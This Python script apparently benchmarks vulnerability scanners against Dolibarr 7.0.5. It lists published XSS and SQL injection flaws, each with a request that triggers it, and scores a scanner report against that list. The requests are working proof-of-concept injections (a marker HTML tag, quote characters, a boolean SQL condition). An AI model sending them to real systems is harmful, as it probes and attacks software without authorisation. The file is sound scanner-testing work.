#!/usr/bin/env python3
"""Scores the generic checks on Dolibarr 7.0.5's published flaws.

prove: score.py --prove     shows that each flaw works in this version
score: score.py REPORT.json shows which of them a scan found"""
import json
import re
import sys
import urllib.parse

import setup

TAG = "<b yw1>"
SQL_ERROR = "error in your SQL syntax|Unknown column"
COMPANY = {"action": "update", "socid": 2, "name": "Globex", "client": 1, "fournisseur": 0, "status": 1, "country_id": 1}
USER = {"action": "update", "id": 2, "lastname": "Alice", "login": "alice", "employee": 1, "admin": 0, "entity": 1}
PRODUCT = {"action": "update", "id": 2, "ref": "P-2", "label": "x", "statut": 1, "statut_buy": 1, "desiredstock": 5}


def quote(v):
    return urllib.parse.quote(v)


# The flaw, its kind, page, parameter, and the request that proves it.
FLAWS = [
    ("CVE-2018-19993", "xss", "/public/notice.php", "transphrase", lambda s: s.get("/public/notice.php?transphrase=" + quote(TAG))),
    ("CVE-2020-14475", "xss", "/public/notice.php", "transkey", lambda s: s.get("/public/notice.php?transkey=" + quote(TAG))),
    ("CVE-2018-19799", "xss", "/exports/export.php", "datatoexport",
     lambda s: s.get("/exports/export.php?step=2&datatoexport=" + quote(TAG))),
    ("CVE-2019-19212", "xss", "/product/fournisseurs.php", "qty",
     lambda s: s.post("/product/fournisseurs.php?id=1&action=add_price", {"id": 1, "action": "add_price", "qty": '">' + TAG})),
    ("CVE-2024-34051", "xss", "/compta/paiement/card.php", "facid",
     lambda s: s.get("/compta/paiement/card.php?id=1&action=valide&facid=" + quote(TAG))),
    ("CVE-2020-9016", "xss", "/public/error-404.php", "Referer", lambda s: s.get("/public/error-404.php", {"Referer": TAG})),
    ("CVE-2018-19995", "xss", "/user/card.php", "address", lambda s: s.post("/user/card.php?id=2", {**USER, "address": "a" + TAG})),
    ("CVE-2018-19995", "xss", "/user/card.php", "town", lambda s: s.post("/user/card.php?id=2", {**USER, "town": "t" + TAG})),
    ("CVE-2020-13828", "xss", "/product/card.php", "label", lambda s: s.post("/product/card.php", {**PRODUCT, "label": "w" + TAG})),
    ("CVE-2020-13828", "xss", "/product/card.php", "customcode",
     lambda s: s.post("/product/card.php", {**PRODUCT, "customcode": "c" + TAG})),
    ("CVE-2020-13828", "xss", "/societe/card.php", "name_alias",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "name_alias": "a" + TAG})),
    ("CVE-2020-13828", "xss", "/adherents/card.php", "societe",
     lambda s: s.post("/adherents/card.php", {"action": "add", "typeid": 1, "morphy": "phy", "lastname": "M", "societe": "s" + TAG})),
    ("CVE-2022-22293", "xss", "/admin/limits.php", "MAIN_MAX_DECIMALS_TOT",
     lambda s: s.post("/admin/limits.php", {"action": "update", "MAIN_MAX_DECIMALS_UNIT": 5, "MAIN_MAX_DECIMALS_TOT": "2" + TAG,
                                            "MAIN_MAX_DECIMALS_SHOWN": 8})),
    ("CVE-2019-25710", "sqli", "/admin/dict.php", "rowid", lambda s: s.get("/admin/dict.php?id=3&action=activate&rowid=9'")),
    ("CVE-2024-5314", "sqli", "/admin/dict.php", "sortfield", lambda s: s.get("/admin/dict.php?id=3&sortfield=zz'&sortorder=ASC")),
    ("CVE-2024-5314", "sqli", "/admin/dict.php", "sortorder", lambda s: s.get("/admin/dict.php?id=3&sortfield=code&sortorder=zz'")),
    ("CVE-2024-5315", "sqli", "/commande/list.php", "sortfield", lambda s: s.get("/commande/list.php?sortfield=zz'&sortorder=ASC")),
    ("CVE-2018-19998", "sqli", "/user/card.php", "employee", lambda s: s.post("/user/card.php?id=2", {**USER, "employee": "1'"})),
    ("CVE-2018-19994", "sqli", "/product/card.php", "desiredstock",
     lambda s: s.post("/product/card.php", {**PRODUCT, "action": "add", "type": 0, "ref": "P-9", "price": 1, "desiredstock": "5'"})),
    ("CVE-2021-36625", "sqli", "/societe/card.php", "country_id",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "country_id": "1'"})),
    ("CVE-2026-33944", "sqli", "/societe/card.php", "lt1",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "country_id": 4, "localtax1assuj_value": 1, "lt1": "1'"})),
    ("CVE-2020-14443", "sqli", "/accountancy/customer/card.php", "id",
     lambda s: s.get("/accountancy/customer/card.php?id=" + quote("1 and 1=1"))),
]


def company(s):
    form = s.get("/societe/card.php?socid=2&action=edit")[2]
    return {**COMPANY, "code_client": re.search(r'name="code_client"[^>]*value="([^"]*)"', form).group(1)}


def prove():
    s = setup.Session()
    if not s.login():
        sys.exit("couldn't sign in")
    ok = 0
    for cve, kind, page, param, request in FLAWS:
        body = request(s)[2]
        want = SQL_ERROR if kind == "sqli" else re.escape(TAG)
        works = bool(re.search(want, body))
        if cve == "CVE-2020-14443":  # its answer shows no error, but follows a condition
            works = "Widget" in body and "Widget" not in s.get("/accountancy/customer/card.php?id=" + quote("1 and 1=2"))[2]
        ok += works
        print("works" if works else "NO   ", cve, page, param)
    print(f"{ok} of {len(FLAWS)} work")


def score(report):
    with open(report) as f:
        found = json.load(f)["findings"]
    hits, got = 0, set()
    for cve, kind, page, param, _ in FLAWS:
        rules = set()
        for x in found:
            loc = x["location"]
            if x["rule_id"].startswith("inject." + kind) and (loc.get("parameter") or "").lower() == param.lower() and \
                    urllib.parse.urlsplit(loc["url"]).path == page:
                rules.add(x["rule_id"])
                got.add(id(x))
        hits += bool(rules)
        print("found " if rules else "missed", cve, page, param, " ".join(sorted(rules)))
    print(f"{hits} of {len(FLAWS)} found")
    print("\nOther injection findings, to look at by hand:")
    for x in found:
        if x["rule_id"].startswith("inject.") and id(x) not in got:
            print("  ", x["rule_id"], x["confidence"], x["location"]["url"][:110], x["location"].get("parameter"))


if __name__ == "__main__":
    if sys.argv[1:] == ["--prove"]:
        prove()
    else:
        score(sys.argv[1])
